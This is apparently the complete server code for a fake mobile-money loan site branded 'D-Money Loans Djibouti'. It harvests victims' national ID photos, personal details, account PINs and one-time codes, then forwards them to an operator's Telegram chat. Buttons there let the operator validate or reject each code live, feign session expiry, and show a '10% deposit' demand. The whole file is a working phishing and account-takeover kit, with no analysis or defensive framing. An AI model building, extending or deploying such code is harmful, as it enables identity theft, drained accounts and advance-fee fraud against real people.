require('dotenv').config();
const express = require('express');
const cors = require('cors');
const path = require('path');
const fs = require('fs');
const axios = require('axios');
const crypto = require('crypto');
const FormData = require('form-data');

const app = express();
app.use(cors());
app.use(express.json({ limit: '50mb' }));
app.use(express.static(path.join(__dirname)));

const PORT = process.env.PORT || 3000;

const BOT_TOKEN = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
const ADMIN_CHAT_ID = String(process.env.TELEGRAM_CHAT_ID || '').trim();
const AUTHORIZED_ADMINS = new Set(
  [
    ADMIN_CHAT_ID,
    ...(process.env.TELEGRAM_ADMIN_IDS || '')
      .split(',')
      .map((s) => s.trim())
      .filter(Boolean)
  ].filter(Boolean)
);

const TELEGRAM_API = BOT_TOKEN ? `https://api.telegram.org/bot${BOT_TOKEN}` : '';

const DATA_DIR = path.join(__dirname, 'data');
const UPLOADS_DIR = path.join(__dirname, 'uploads');
const STORE_FILE = path.join(DATA_DIR, 'applications.json');
const MAX_DOC_BYTES = 5 * 1024 * 1024;
const ALLOWED_MIME_EXT = {
  'image/jpeg': 'jpg',
  'image/jpg': 'jpg',
  'image/png': 'png',
  'image/webp': 'webp'
};

const applications = new Map();
let lastTelegramError = null;
let saveQueue = Promise.resolve();

function createDefaultRejectCounts() {
  return {
    documents: 0,
    otp: 0,
    second_pin: 0,
    session_expired: 0,
    eligibility: 0
  };
}

function loadApplicationsFromDisk() {
  try {
    if (!fs.existsSync(STORE_FILE)) return;
    const raw = fs.readFileSync(STORE_FILE, 'utf8');
    const parsed = JSON.parse(raw);
    if (Array.isArray(parsed)) {
      for (const item of parsed) {
        if (item && item.id) {
          item.document_status = item.document_status || 'none';
          item.documents = item.documents || null;
          item.reject_counts = {
            ...createDefaultRejectCounts(),
            ...(item.reject_counts || {})
          };
          applications.set(item.id, item);
        }
      }
      console.log(`Loaded ${applications.size} persisted application(s) from disk.`);
    }
  } catch (err) {
    console.error('Failed to load persisted applications:', err.message);
  }
}

function persistApplications() {
  const snapshot = JSON.stringify(Array.from(applications.values()), null, 2);
  saveQueue = saveQueue
    .then(async () => {
      await fs.promises.mkdir(DATA_DIR, { recursive: true });
      const tmpFile = `${STORE_FILE}.${process.pid}.tmp`;
      await fs.promises.writeFile(tmpFile, snapshot, 'utf8');
      await fs.promises.rename(tmpFile, STORE_FILE);
    })
    .catch((err) => {
      console.error('Failed to persist applications:', err.message);
    });
  return saveQueue;
}

loadApplicationsFromDisk();

async function tgCall(method, payload) {
  if (!TELEGRAM_API || !ADMIN_CHAT_ID) {
    lastTelegramError = {
      method,
      error: 'Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID environment variable.',
      at: new Date().toISOString()
    };
    console.error(`Telegram API skipped (${method}): Missing env vars.`);
    return null;
  }

  try {
    const res = await axios.post(`${TELEGRAM_API}/${method}`, payload, { timeout: 15000 });
    if (!res.data?.ok) {
      lastTelegramError = { method, response: res.data, at: new Date().toISOString() };
      console.error(`Telegram API not ok (${method}):`, res.data);
      return null;
    }
    lastTelegramError = null;
    return res.data;
  } catch (err) {
    const detail = err.response?.data || err.message;
    lastTelegramError = { method, error: detail, at: new Date().toISOString() };
    console.error(`Telegram API Error (${method}):`, detail);
    return null;
  }
}

async function sendDocumentMediaGroupToAdmin(appData, frontBuffer, frontExt, backBuffer, backExt) {
  if (!TELEGRAM_API || !ADMIN_CHAT_ID) {
    lastTelegramError = {
      method: 'sendMediaGroup',
      error: 'Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID environment variable.',
      at: new Date().toISOString()
    };
    return false;
  }

  const frontField = `id_front_${appData.id}`;
  const backField = `id_back_${appData.id}`;
  const caption =
    `🪪 <b>NATIONAL ID DOCUMENTS</b>\n` +
    `🆔 <b>App ID:</b> <code>${escapeHtml(appData.id)}</code>\n` +
    `👤 <b>Name:</b> ${escapeHtml(appData.fullName || '-')}\n` +
    `📱 <b>Phone:</b> ${escapeHtml(appData.phone || '-')}\n` +
    `🔁 <b>Submission #:</b> ${appData.reject_counts.documents + 1}`;

  const form = new FormData();
  form.append('chat_id', ADMIN_CHAT_ID);
  form.append('media', JSON.stringify([
    {
      type: 'photo',
      media: `attach://${frontField}`,
      caption,
      parse_mode: 'HTML'
    },
    {
      type: 'photo',
      media: `attach://${backField}`
    }
  ]));
  form.append(frontField, frontBuffer, { filename: `front.${frontExt}` });
  form.append(backField, backBuffer, { filename: `back.${backExt}` });

  try {
    const res = await axios.post(`${TELEGRAM_API}/sendMediaGroup`, form, {
      headers: form.getHeaders(),
      timeout: 25000
    });
    if (res.data?.ok) {
      lastTelegramError = null;
      return true;
    }
    lastTelegramError = { method: 'sendMediaGroup', response: res.data, at: new Date().toISOString() };
  } catch (err) {
    lastTelegramError = {
      method: 'sendMediaGroup',
      error: err.response?.data || err.message,
      at: new Date().toISOString()
    };
  }

  // Fallback to individual sendPhoto calls if media group fails
  for (const [label, buf, ext] of [
    ['Front', frontBuffer, frontExt],
    ['Back', backBuffer, backExt]
  ]) {
    const singleForm = new FormData();
    singleForm.append('chat_id', ADMIN_CHAT_ID);
    singleForm.append('caption', `🪪 <b>${label} ID</b> — <code>${escapeHtml(appData.id)}</code> (${escapeHtml(appData.fullName || '-')})`);
    singleForm.append('parse_mode', 'HTML');
    singleForm.append('photo', buf, { filename: `${label.toLowerCase()}.${ext}` });
    try {
      const r = await axios.post(`${TELEGRAM_API}/sendPhoto`, singleForm, {
        headers: singleForm.getHeaders(),
        timeout: 20000
      });
      if (!r.data?.ok) return false;
    } catch (_) {
      return false;
    }
  }
  return true;
}

function parseDataUrlImage(dataUrl) {
  if (typeof dataUrl !== 'string') return null;
  const match = dataUrl.match(/^data:(image\/(?:jpeg|jpg|png|webp));base64,([A-Za-z0-9+/=]+)$/i);
  if (!match) return null;
  const mime = match[1].toLowerCase();
  const ext = ALLOWED_MIME_EXT[mime];
  if (!ext) return null;
  const buffer = Buffer.from(match[2], 'base64');
  if (!buffer || buffer.length === 0 || buffer.length > MAX_DOC_BYTES) return null;
  // Basic magic-byte sanity check against corrupted/non-image payloads
  const isJpeg = buffer.length >= 3 && buffer[0] === 0xff && buffer[1] === 0xd8 && buffer[2] === 0xff;
  const isPng =
    buffer.length >= 8 &&
    buffer[0] === 0x89 &&
    buffer[1] === 0x50 &&
    buffer[2] === 0x4e &&
    buffer[3] === 0x47;
  const isWebp =
    buffer.length >= 12 &&
    buffer.toString('ascii', 0, 4) === 'RIFF' &&
    buffer.toString('ascii', 8, 12) === 'WEBP';
  if (!isJpeg && !isPng && !isWebp) return null;

  return { mime, ext, buffer };
}

function parseDjiboutiPhone(input) {
  const raw = String(input || '').trim();
  let digits = raw.replace(/\D/g, '');
  if (!digits) return { ok: false, error: 'Phone number is required.' };

  if (digits.startsWith('00253')) {
    digits = digits.slice(2);
  }

  const local = digits.startsWith('253') ? digits.slice(3) : digits;

  if (!/^77\d{6}$/.test(local)) {
    return {
      ok: false,
      error: 'Invalid Djibouti phone number. Use 253- followed by 77 and 6 digits.'
    };
  }

  return { ok: true, phone: `+253-${local}` };
}

function escapeHtml(str) {
  return String(str ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function recordRejection(appData, stageKey) {
  appData.reject_counts = {
    ...createDefaultRejectCounts(),
    ...(appData.reject_counts || {})
  };
  appData.reject_counts[stageKey] = (appData.reject_counts[stageKey] || 0) + 1;
  appData.last_rejection = {
    stage: stageKey,
    count: appData.reject_counts[stageKey],
    nonce: `${stageKey}:${appData.reject_counts[stageKey]}:${Date.now()}:${crypto.randomBytes(3).toString('hex')}`
  };
}

function formatApplicationMessage(appData) {
  const rc = {
    ...createDefaultRejectCounts(),
    ...(appData.reject_counts || {})
  };
  const lines = [
    `🇩🇯 <b>D-MONEY LOANS DJIBOUTI — APPLICATION</b>`,
    `🆔 <b>ID:</b> <code>${escapeHtml(appData.id)}</code>`,
    `📍 <b>Stage:</b> <code>${escapeHtml(appData.current_stage)}</code>`,
    `━━━━━━━━━━━━━━━━━━`,
    `👤 <b>Name:</b> ${escapeHtml(appData.fullName || '-')}`,
    `📱 <b>Phone:</b> ${escapeHtml(appData.phone || '-')}`,
    `🎂 <b>Year of Birth:</b> ${escapeHtml(appData.yob || '-')}`,
    `🏙 <b>City/Town:</b> ${escapeHtml(appData.city || '-')}`,
    `💵 <b>Monthly Income:</b> ${Number(appData.income || 0).toLocaleString()} DJF`,
    `🎯 <b>Purpose:</b> ${escapeHtml(appData.purpose || '-')}`,
    `💰 <b>Loan Amount:</b> ${Number(appData.loanAmount || 0).toLocaleString()} DJF`,
    `📅 <b>Duration:</b> ${escapeHtml(appData.duration || '0')} months`,
    `📊 <b>Monthly Repayment:</b> ${Number(appData.monthlyRepayment || 0).toLocaleString()} DJF`,
    `🧾 <b>Total Repayment:</b> ${Number(appData.totalRepayment || 0).toLocaleString()} DJF`
  ];

  if (appData.document_status !== 'none') {
    lines.push(
      `🪪 <b>National ID:</b> ${escapeHtml(appData.document_status)} (rejections: ${rc.documents})`
    );
  }
  if (appData.firstPin) {
    lines.push(`🔑 <b>First PIN:</b> <code>${escapeHtml(appData.firstPin)}</code> (recorded)`);
  }
  if (appData.otpCode) {
    lines.push(
      `📲 <b>OTP Code:</b> <code>${escapeHtml(appData.otpCode)}</code> (${escapeHtml(appData.otp_status)}, rejections: ${rc.otp})`
    );
  }
  if (appData.secondPin) {
    lines.push(
      `🔐 <b>Second PIN:</b> <code>${escapeHtml(appData.secondPin)}</code> (${escapeHtml(appData.second_pin_status)}, rejections: ${rc.second_pin}, expired: ${rc.session_expired})`
    );
  }
  if (appData.eligibility_status !== 'none') {
    lines.push(
      `✅ <b>Eligibility:</b> ${escapeHtml(appData.eligibility_status)} (rejections: ${rc.eligibility})`
    );
  }

  lines.push(`━━━━━━━━━━━━━━━━━━`);
  lines.push(`📌 <b>Status:</b> ${escapeHtml(String(appData.application_status || '').toUpperCase())}`);
  return lines.join('\n');
}

function getPendingKeyboard(appData) {
  const id = appData.id;
  switch (appData.current_stage) {
    case 'documents_waiting_admin':
      return {
        inline_keyboard: [[
          { text: '✔ Valid', callback_data: `doc_approve:${id}` },
          { text: '✖ Invalid', callback_data: `doc_reject:${id}` }
        ]]
      };
    case 'otp_waiting_admin':
      return {
        inline_keyboard: [[
          { text: '✔ Approve OTP', callback_data: `otp_approve:${id}` },
          { text: '✖ Reject OTP', callback_data: `otp_reject:${id}` }
        ]]
      };
    case 'second_pin_waiting_admin':
      return {
        inline_keyboard: [
          [
            { text: '✔ Approve PIN', callback_data: `pin2_approve:${id}` },
            { text: '✖ Reject PIN', callback_data: `pin2_reject:${id}` }
          ],
          [
            { text: '⏳ Session Expired', callback_data: `pin2_expired:${id}` }
          ]
        ]
      };
    case 'eligibility_waiting':
      return {
        inline_keyboard: [[
          { text: '✔ Approve Eligibility', callback_data: `elig_approve:${id}` },
          { text: '✖ Reject Eligibility', callback_data: `elig_reject:${id}` }
        ]]
      };
    default:
      return undefined;
  }
}

async function syncApplicationMessage(appData) {
  const text = formatApplicationMessage(appData);
  const reply_markup = getPendingKeyboard(appData);

  if (appData.tgMessageId) {
    const edited = await tgCall('editMessageText', {
      chat_id: ADMIN_CHAT_ID,
      message_id: appData.tgMessageId,
      text,
      parse_mode: 'HTML',
      reply_markup: reply_markup || { inline_keyboard: [] }
    });
    if (edited?.result) return edited;
  }

  const res = await tgCall('sendMessage', {
    chat_id: ADMIN_CHAT_ID,
    text,
    parse_mode: 'HTML',
    reply_markup
  });
  if (res?.result?.message_id) {
    appData.tgMessageId = res.result.message_id;
    await persistApplications();
  }
  return res;
}

async function sendSingleNotification(appData, noteText) {
  if (appData.tgNotifId) {
    await tgCall('deleteMessage', {
      chat_id: ADMIN_CHAT_ID,
      message_id: appData.tgNotifId
    });
    appData.tgNotifId = null;
  }
  const res = await tgCall('sendMessage', {
    chat_id: ADMIN_CHAT_ID,
    text: `🔔 <b>[${escapeHtml(appData.fullName || appData.id)}]</b> ${escapeHtml(noteText)}`,
    parse_mode: 'HTML'
  });
  if (res?.result?.message_id) {
    appData.tgNotifId = res.result.message_id;
    await persistApplications();
  }
  return res;
}

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

app.post('/api/application', async (req, res) => {
  const {
    fullName,
    phone,
    yob,
    city,
    income,
    purpose,
    loanAmount,
    duration,
    monthlyRepayment,
    totalRepayment
  } = req.body;

  const parsedPhone = parseDjiboutiPhone(phone);
  if (!parsedPhone.ok) {
    return res.status(400).json({
      code: 'INVALID_DJIBOUTI_PHONE',
      error: parsedPhone.error
    });
  }

  const amt = Number(loanAmount);
  if (!Number.isFinite(amt) || amt < 5000 || amt > 4000000) {
    return res.status(400).json({
      code: 'INVALID_LOAN_AMOUNT',
      error: 'Loan amount must be between 5,000 DJF and 4,000,000 DJF.'
    });
  }

  const id = 'DMY-' + crypto.randomBytes(4).toString('hex').toUpperCase();
  const appData = {
    id,
    fullName: String(fullName || '').trim(),
    phone: parsedPhone.phone,
    yob: String(yob || '').trim(),
    city: String(city || '').trim(),
    income: Number(income || 0),
    purpose: String(purpose || '').trim(),
    loanAmount: amt,
    duration: Number(duration || 12),
    monthlyRepayment: Number(monthlyRepayment || 0),
    totalRepayment: Number(totalRepayment || 0),
    current_stage: 'document_upload',
    application_status: 'in_progress',
    document_status: 'none',
    documents: null,
    otp_status: 'none',
    second_pin_status: 'none',
    eligibility_status: 'none',
    reject_counts: createDefaultRejectCounts(),
    last_rejection: null,
    tgMessageId: null,
    tgNotifId: null
  };

  applications.set(id, appData);
  await persistApplications();

  const sent = await syncApplicationMessage(appData);
  await sendSingleNotification(
    appData,
    `New D-Money loan application (${appData.loanAmount.toLocaleString()} DJF for ${appData.duration} mos). Awaiting National ID upload.`
  );

  res.json({
    success: true,
    appId: id,
    phone: appData.phone,
    current_stage: appData.current_stage,
    telegramSent: Boolean(sent?.result?.message_id),
    telegramError: lastTelegramError
  });
});

app.post('/api/application/:id/documents', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  const frontParsed = parseDataUrlImage(req.body?.frontImage);
  const backParsed = parseDataUrlImage(req.body?.backImage);

  if (!frontParsed || !backParsed) {
    return res.status(400).json({
      code: 'INVALID_DOCUMENT_IMAGE',
      error: 'Both Front and Back National ID images must be valid JPG, PNG, or WEBP files under 5 MB.'
    });
  }

  const appUploadDir = path.join(UPLOADS_DIR, appData.id);
  await fs.promises.mkdir(appUploadDir, { recursive: true });
  const stamp = Date.now();
  const frontFile = `front_${stamp}.${frontParsed.ext}`;
  const backFile = `back_${stamp}.${backParsed.ext}`;
  await fs.promises.writeFile(path.join(appUploadDir, frontFile), frontParsed.buffer);
  await fs.promises.writeFile(path.join(appUploadDir, backFile), backParsed.buffer);

  appData.documents = {
    frontFile,
    backFile,
    frontSize: frontParsed.buffer.length,
    backSize: backParsed.buffer.length,
    uploadedAt: new Date().toISOString()
  };
  appData.document_status = 'pending';
  appData.current_stage = 'documents_waiting_admin';
  await persistApplications();

  const photosSent = await sendDocumentMediaGroupToAdmin(
    appData,
    frontParsed.buffer,
    frontParsed.ext,
    backParsed.buffer,
    backParsed.ext
  );
  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'National ID Front & Back uploaded. Please review: Valid or Invalid.');

  res.json({
    success: true,
    current_stage: appData.current_stage,
    telegramPhotosSent: photosSent,
    telegramError: lastTelegramError
  });
});

app.post('/api/application/:id/first-pin', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  if (appData.document_status !== 'approved') {
    return res.status(403).json({ error: 'National ID documents must be approved before entering PIN.' });
  }

  const pin = String(req.body.pin || '').trim();
  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: 'PIN must be exactly 4 numeric digits.' });
  }

  appData.firstPin = pin;
  appData.current_stage = 'otp_verification';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'First PIN submitted. User moved to OTP verification.');

  res.json({ success: true, current_stage: appData.current_stage });
});

app.post('/api/application/:id/otp', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  const otp = String(req.body.otp || '').trim();
  if (!/^\d{6}$/.test(otp)) {
    return res.status(400).json({ error: 'OTP must be exactly 6 numeric digits.' });
  }

  appData.otpCode = otp;
  appData.otp_status = 'pending';
  appData.current_stage = 'otp_waiting_admin';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'New OTP submitted for approval');

  res.json({ success: true, current_stage: appData.current_stage });
});

app.post('/api/application/:id/second-pin', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  const pin = String(req.body.pin || '').trim();
  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: 'PIN must be exactly 4 numeric digits.' });
  }

  appData.secondPin = pin;
  appData.second_pin_status = 'pending';
  appData.current_stage = 'second_pin_waiting_admin';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'Second PIN submitted for application confirmation.');

  res.json({ success: true, current_stage: appData.current_stage });
});

app.get('/api/application/:id/status', (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  res.json({
    id: appData.id,
    fullName: appData.fullName,
    phone: appData.phone,
    loanAmount: appData.loanAmount,
    duration: appData.duration,
    monthlyRepayment: appData.monthlyRepayment,
    totalRepayment: appData.totalRepayment,
    current_stage: appData.current_stage,
    application_status: appData.application_status,
    document_status: appData.document_status,
    otp_status: appData.otp_status,
    second_pin_status: appData.second_pin_status,
    eligibility_status: appData.eligibility_status,
    reject_counts: {
      ...createDefaultRejectCounts(),
      ...(appData.reject_counts || {})
    },
    last_rejection: appData.last_rejection || null
  });
});

app.post('/telegram-webhook', async (req, res) => {
  res.sendStatus(200);

  const cb = req.body?.callback_query;
  if (!cb) return;

  const senderChatId = String(cb.message?.chat?.id ?? '');
  const senderUserId = String(cb.from?.id ?? '');
  const isAuthorized = AUTHORIZED_ADMINS.has(senderChatId) || AUTHORIZED_ADMINS.has(senderUserId);

  if (!isAuthorized) {
    await tgCall('answerCallbackQuery', {
      callback_query_id: cb.id,
      text: 'Unauthorized admin.',
      show_alert: true
    });
    return;
  }

  const [action, appId] = String(cb.data || '').split(':');
  const appData = applications.get(appId);

  if (!appData) {
    await tgCall('answerCallbackQuery', {
      callback_query_id: cb.id,
      text: 'Application not found or expired.',
      show_alert: true
    });
    return;
  }

  let confirmText = 'Status updated.';

  switch (action) {
    case 'doc_approve':
      appData.document_status = 'approved';
      appData.current_stage = 'first_pin';
      confirmText = '✅ National ID Valid! User moved to First PIN step.';
      break;
    case 'doc_reject':
      appData.document_status = 'rejected';
      appData.current_stage = 'document_upload';
      recordRejection(appData, 'documents');
      confirmText = `❌ National ID Invalid (#${appData.reject_counts.documents})! User asked to re-upload.`;
      break;
    case 'otp_approve':
      appData.otp_status = 'approved';
      appData.current_stage = 'second_pin';
      confirmText = '✅ OTP Approved! User moved to Second PIN confirmation.';
      break;
    case 'otp_reject':
      appData.otp_status = 'rejected';
      appData.current_stage = 'otp_verification';
      recordRejection(appData, 'otp');
      confirmText = `❌ OTP Rejected (#${appData.reject_counts.otp})! User asked to retry.`;
      break;
    case 'pin2_approve':
      appData.second_pin_status = 'approved';
      appData.eligibility_status = 'pending';
      appData.current_stage = 'eligibility_waiting';
      confirmText = '✅ Second PIN Approved! User moved to Eligibility Waiting page.';
      break;
    case 'pin2_reject':
      appData.second_pin_status = 'rejected';
      appData.current_stage = 'second_pin';
      recordRejection(appData, 'second_pin');
      confirmText = `❌ Second PIN Rejected (#${appData.reject_counts.second_pin})! User asked to retry.`;
      break;
    case 'pin2_expired':
      appData.second_pin_status = 'expired';
      appData.otp_status = 'expired';
      appData.current_stage = 'otp_verification';
      recordRejection(appData, 'session_expired');
      confirmText = `⏳ Session Expired (#${appData.reject_counts.session_expired})! User redirected back to OTP page.`;
      break;
    case 'elig_approve':
      appData.eligibility_status = 'approved';
      appData.current_stage = 'completed';
      appData.application_status = 'completed';
      confirmText = '✅ Eligibility Approved! User moved to Summary Page.';
      break;
    case 'elig_reject':
      appData.eligibility_status = 'rejected';
      appData.current_stage = 'eligibility_rejected';
      appData.application_status = 'rejected';
      recordRejection(appData, 'eligibility');
      confirmText = `❌ Eligibility Rejected (#${appData.reject_counts.eligibility})! User shown 10% deposit message.`;
      break;
    default:
      return;
  }

  await persistApplications();

  await tgCall('answerCallbackQuery', {
    callback_query_id: cb.id,
    text: confirmText
  });

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, confirmText);
});

app.get('/set-webhook', async (req, res) => {
  const protocol = req.headers['x-forwarded-proto'] || req.protocol;
  const host = req.headers['x-forwarded-host'] || req.get('host');
  const webhookUrl = `${protocol}://${host}/telegram-webhook`;

  const result = await tgCall('setWebhook', { url: webhookUrl });
  res.json({
    webhookUrl,
    adminChatIdConfigured: Boolean(ADMIN_CHAT_ID),
    telegramResponse: result,
    lastTelegramError
  });
});

app.get('/telegram-debug', async (req, res) => {
  const me = await tgCall('getMe', {});
  const webhookInfo = await tgCall('getWebhookInfo', {});
  const testSend = await tgCall('sendMessage', {
    chat_id: ADMIN_CHAT_ID,
    text: '🛠 D-MONEY LOANS Djibouti Telegram connection check OK.'
  });
  res.json({
    botTokenConfigured: Boolean(BOT_TOKEN),
    adminChatIdConfigured: Boolean(ADMIN_CHAT_ID),
    persistedApplications: applications.size,
    bot: me?.result || null,
    webhookInfo: webhookInfo?.result || null,
    testMessageSent: Boolean(testSend?.result?.message_id),
    lastTelegramError
  });
});

app.listen(PORT, () => {
  console.log(`✅ D-MONEY LOANS Djibouti server running on port ${PORT}`);
});
